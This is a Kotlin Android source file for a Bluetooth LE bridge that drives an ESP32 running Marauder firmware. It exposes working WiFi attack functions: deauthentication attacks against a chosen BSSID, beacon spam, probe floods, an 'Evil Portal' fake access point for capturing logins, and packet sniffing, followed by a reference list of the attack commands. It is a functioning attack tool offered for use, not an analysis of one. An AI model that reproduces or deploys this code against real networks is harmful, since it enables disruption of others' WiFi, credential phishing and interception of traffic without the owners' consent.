package com.bai.studio.ble

import android.annotation.SuppressLint
import android.bluetooth.*
import android.content.Context
import com.bai.studio.security.SecurityUtils
import kotlinx.coroutines.channels.Channel
import kotlinx.coroutines.flow.*
import java.util.UUID

/**
 * ESP32 Marauder Bridge
 *
 * Connects to an ESP32 running Marauder firmware via BLE or serial.
 * Provides WiFi attack capabilities:
 * - WiFi scanning and SSID enumeration
 * - Deauthentication attacks
 * - Beacon spam
 * - Probe requests
 * - Evil Portal hosting
 * - Packet sniffing
 */
class MarauderBridge(
    private val context: Context
) {
    companion object {
        // ESP32 Marauder BLE service UUIDs
        val MARAUDER_SERVICE_UUID: UUID = UUID.fromString("4fafc201-1fb5-459e-8fcc-c5c9c331914b")
        val MARAUDER_TX_CHAR_UUID: UUID = UUID.fromString("beb5483e-36e1-4688-b7f5-ea07361b26a8")
        val MARAUDER_RX_CHAR_UUID: UUID = UUID.fromString("beb5483e-36e1-4688-b7f5-ea07361b26a9")
        private const val MAX_RESPONSE_BUFFER_CHARS = 65_536
        private const val MAX_SCAN_RESULTS = 500
        private val MAC_REGEX = Regex("^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")
    }

    private var bluetoothGatt: BluetoothGatt? = null
    private var txCharacteristic: BluetoothGattCharacteristic? = null
    private var rxCharacteristic: BluetoothGattCharacteristic? = null

    private val _connectionState = MutableStateFlow(MarauderConnectionState.DISCONNECTED)
    val connectionState: StateFlow<MarauderConnectionState> = _connectionState.asStateFlow()

    private val _responses = Channel<String>(Channel.BUFFERED)
    val responses: Flow<String> = _responses.receiveAsFlow()

    private val _scanResults = MutableStateFlow<List<WiFiNetwork>>(emptyList())
    val scanResults: StateFlow<List<WiFiNetwork>> = _scanResults.asStateFlow()

    private val _attackStatus = MutableStateFlow<AttackStatus>(AttackStatus.Idle)
    val attackStatus: StateFlow<AttackStatus> = _attackStatus.asStateFlow()

    private val responseBuffer = StringBuilder()
    private val bufferLock = Any()
    private val scanResultsMap = LinkedHashMap<String, WiFiNetwork>()

    // ==================== Connection ====================

    @SuppressLint("MissingPermission")
    fun connect(device: BluetoothDevice) {
        disconnect()
        _connectionState.value = MarauderConnectionState.CONNECTING
        bluetoothGatt = device.connectGatt(context, false, gattCallback)
    }

    @SuppressLint("MissingPermission")
    fun disconnect() {
        synchronized(bufferLock) {
            responseBuffer.clear()
        }
        txCharacteristic = null
        rxCharacteristic = null
        try {
            bluetoothGatt?.disconnect()
            bluetoothGatt?.close()
        } catch (_: Exception) {
        }
        bluetoothGatt = null
        _connectionState.value = MarauderConnectionState.DISCONNECTED
    }

    private val gattCallback = object : BluetoothGattCallback() {
        @SuppressLint("MissingPermission")
        override fun onConnectionStateChange(gatt: BluetoothGatt, status: Int, newState: Int) {
            when (newState) {
                BluetoothProfile.STATE_CONNECTED -> {
                    _connectionState.value = MarauderConnectionState.DISCOVERING
                    gatt.discoverServices()
                }
                BluetoothProfile.STATE_DISCONNECTED -> {
                    _connectionState.value = MarauderConnectionState.DISCONNECTED
                }
            }
        }

        @SuppressLint("MissingPermission")
        override fun onServicesDiscovered(gatt: BluetoothGatt, status: Int) {
            if (status == BluetoothGatt.GATT_SUCCESS) {
                val service = gatt.getService(MARAUDER_SERVICE_UUID)
                if (service != null) {
                    txCharacteristic = service.getCharacteristic(MARAUDER_TX_CHAR_UUID)
                    rxCharacteristic = service.getCharacteristic(MARAUDER_RX_CHAR_UUID)

                    // Enable notifications on RX characteristic
                    rxCharacteristic?.let { char ->
                        gatt.setCharacteristicNotification(char, true)
                        char.descriptors.forEach { desc ->
                            desc.value = BluetoothGattDescriptor.ENABLE_NOTIFICATION_VALUE
                            gatt.writeDescriptor(desc)
                        }
                    }

                    _connectionState.value = MarauderConnectionState.CONNECTED
                } else {
                    _connectionState.value = MarauderConnectionState.ERROR
                }
            }
        }

        override fun onCharacteristicChanged(
            gatt: BluetoothGatt,
            characteristic: BluetoothGattCharacteristic,
            value: ByteArray
        ) {
            if (characteristic.uuid == MARAUDER_RX_CHAR_UUID) {
                val response = String(value, Charsets.UTF_8)
                processResponse(response)
            }
        }
    }

    private fun processResponse(response: String) {
        val completedLines = mutableListOf<String>()
        synchronized(bufferLock) {
            if (responseBuffer.length + response.length > MAX_RESPONSE_BUFFER_CHARS) {
                responseBuffer.clear()
            }
            responseBuffer.append(response)

            var lineEnd = responseBuffer.indexOf("\n")
            while (lineEnd >= 0) {
                val line = responseBuffer.substring(0, lineEnd).trim()
                responseBuffer.delete(0, lineEnd + 1)
                if (line.isNotEmpty()) {
                    completedLines.add(line)
                }
                lineEnd = responseBuffer.indexOf("\n")
            }
        }

        for (line in completedLines) {
            _responses.trySend(line)
            parseMarauderOutput(line)
        }
    }

    private fun parseMarauderOutput(line: String) {
        // Parse scan results
        if (line.contains("SSID:") || line.contains("Channel:")) {
            parseWiFiNetwork(line)?.let { network ->
                val key = network.bssid.ifBlank { network.ssid }.uppercase()
                synchronized(scanResultsMap) {
                    if (scanResultsMap.size >= MAX_SCAN_RESULTS && !scanResultsMap.containsKey(key)) {
                        val oldest = scanResultsMap.keys.firstOrNull()
                        if (oldest != null) scanResultsMap.remove(oldest)
                    }
                    scanResultsMap[key] = network
                    _scanResults.value = scanResultsMap.values.toList()
                }
            }
        }

        // Parse attack status
        when {
            line.contains("Attack started") -> _attackStatus.value = AttackStatus.Running(line)
            line.contains("Attack stopped") -> _attackStatus.value = AttackStatus.Stopped
            line.contains("Error") -> _attackStatus.value = AttackStatus.Error(line)
        }
    }

    private fun parseWiFiNetwork(line: String): WiFiNetwork? {
        val ssidMatch = Regex("SSID:\\s*(.+?)(?=\\s+(?:BSSID|Channel|RSSI|Enc):|$)").find(line)
        val bssidMatch = Regex("BSSID:\\s*([A-Fa-f0-9:]{17})").find(line)
        val channelMatch = Regex("Channel:\\s*(\\d+)").find(line)
        val rssiMatch = Regex("RSSI:\\s*(-?\\d+)").find(line)
        val encMatch = Regex("Enc:\\s*([\\w/-]+)").find(line)

        val ssid = ssidMatch?.groupValues?.get(1)?.trim()?.takeIf { it.isNotEmpty() } ?: return null

        return WiFiNetwork(
            ssid = ssid,
            bssid = bssidMatch?.groupValues?.get(1)?.uppercase() ?: "",
            channel = (channelMatch?.groupValues?.get(1)?.toIntOrNull() ?: 0).coerceIn(0, 196),
            rssi = (rssiMatch?.groupValues?.get(1)?.toIntOrNull() ?: -100).coerceIn(-120, 0),
            encryption = encMatch?.groupValues?.get(1) ?: "Unknown"
        )
    }

    // ==================== Commands ====================

    @SuppressLint("MissingPermission")
    private fun sendCommand(command: String) {
        val gatt = bluetoothGatt ?: return
        val char = txCharacteristic ?: return
        val safeCmd = runCatching { SecurityUtils.validateCliCommand(command) }.getOrNull() ?: return

        char.value = "$safeCmd\n".toByteArray(Charsets.UTF_8)
        gatt.writeCharacteristic(char)
    }

    // WiFi Scanning
    fun scanWiFi() {
        synchronized(scanResultsMap) {
            scanResultsMap.clear()
        }
        _scanResults.value = emptyList()
        sendCommand("scanap")
    }

    fun stopScan() {
        sendCommand("stopscan")
    }

    // Deauth Attack
    fun deauthAttack(targetBssid: String? = null) {
        if (targetBssid != null) {
            val clean = targetBssid.trim()
            if (!MAC_REGEX.matches(clean)) {
                _attackStatus.value = AttackStatus.Error("Invalid BSSID MAC: $targetBssid")
                return
            }
            _attackStatus.value = AttackStatus.Starting
            sendCommand("attack -t deauth -c $clean")
        } else {
            _attackStatus.value = AttackStatus.Starting
            sendCommand("attack -t deauth")
        }
    }

    fun beaconSpam(ssids: List<String>) {
        _attackStatus.value = AttackStatus.Starting
        ssids.forEach { rawSsid ->
            val safeSsid = sanitizeQuotedArg(rawSsid, 32)
            if (safeSsid.isNotEmpty()) {
                sendCommand("ssid -a -n \"$safeSsid\"")
            }
        }
        sendCommand("attack -t beacon -l")
    }

    fun randomBeaconSpam(count: Int = 50) {
        _attackStatus.value = AttackStatus.Starting
        sendCommand("attack -t beacon -r -n ${count.coerceIn(1, 500)}")
    }

    fun rickrollBeacon() {
        _attackStatus.value = AttackStatus.Starting
        sendCommand("attack -t rickroll")
    }

    fun probeFlood() {
        _attackStatus.value = AttackStatus.Starting
        sendCommand("attack -t probe")
    }

    fun startEvilPortal(ssid: String) {
        val safeSsid = sanitizeQuotedArg(ssid, 32).ifEmpty { "FreeWiFi" }
        sendCommand("evilportal -c setap -s \"$safeSsid\"")
        sendCommand("evilportal -c start")
    }

    fun stopEvilPortal() {
        sendCommand("evilportal -c stop")
    }

    fun startSniffer(channel: Int = 1) {
        sendCommand("sniff -c ${channel.coerceIn(1, 14)}")
    }

    private fun sanitizeQuotedArg(input: String, maxLen: Int): String {
        return input
            .filter { it.code >= 0x20 && it != '"' && it != ';' && it != '`' }
            .replace("$(", "")
            .trim()
            .take(maxLen)
    }

    fun stopSniffer() {
        sendCommand("sniff -s")
    }

    fun stopAttack() {
        sendCommand("stopscan")
        _attackStatus.value = AttackStatus.Stopped
    }

    fun sendRawCommand(command: String) {
        sendCommand(command)
    }

    fun getInfo() {
        sendCommand("info")
    }

    fun getHelp() {
        sendCommand("help")
    }
}

// ==================== Data Classes ====================

enum class MarauderConnectionState {
    DISCONNECTED,
    CONNECTING,
    DISCOVERING,
    CONNECTED,
    ERROR
}

data class WiFiNetwork(
    val ssid: String,
    val bssid: String,
    val channel: Int,
    val rssi: Int,
    val encryption: String,
    val firstSeen: Long = System.currentTimeMillis(),
    val lastSeen: Long = System.currentTimeMillis()
)

sealed class AttackStatus {
    object Idle : AttackStatus()
    object Starting : AttackStatus()
    data class Running(val details: String) : AttackStatus()
    object Stopped : AttackStatus()
    data class Error(val message: String) : AttackStatus()
}

// ==================== Marauder Commands Reference ====================

/**
 * Marauder Command Reference
 *
 * Scanning:
 * - scanap: Scan for access points
 * - scansta: Scan for stations
 * - stopscan: Stop scanning
 *
 * Attacks:
 * - attack -t deauth: Deauthentication attack
 * - attack -t beacon: Beacon spam
 * - attack -t probe: Probe request flood
 * - attack -t rickroll: Rickroll beacon spam
 *
 * SSID Management:
 * - ssid -a -n "name": Add SSID
 * - ssid -r -i index: Remove SSID
 * - ssid -c: Clear SSIDs
 *
 * Evil Portal:
 * - evilportal -c start: Start portal
 * - evilportal -c stop: Stop portal
 * - evilportal -c setap -s "ssid": Set AP name
 *
 * Sniffing:
 * - sniff -c channel: Start sniffing
 * - sniff -s: Stop sniffing
 *
 * General:
 * - info: Device info
 * - help: Command help
 * - reboot: Reboot device
 */
object MarauderCommands {
    val SCAN_AP = "scanap"
    val SCAN_STATIONS = "scansta"
    val STOP_SCAN = "stopscan"

    val DEAUTH = "attack -t deauth"
    val BEACON_SPAM = "attack -t beacon"
    val PROBE_FLOOD = "attack -t probe"
    val RICKROLL = "attack -t rickroll"

    val INFO = "info"
    val HELP = "help"
    val REBOOT = "reboot"
}
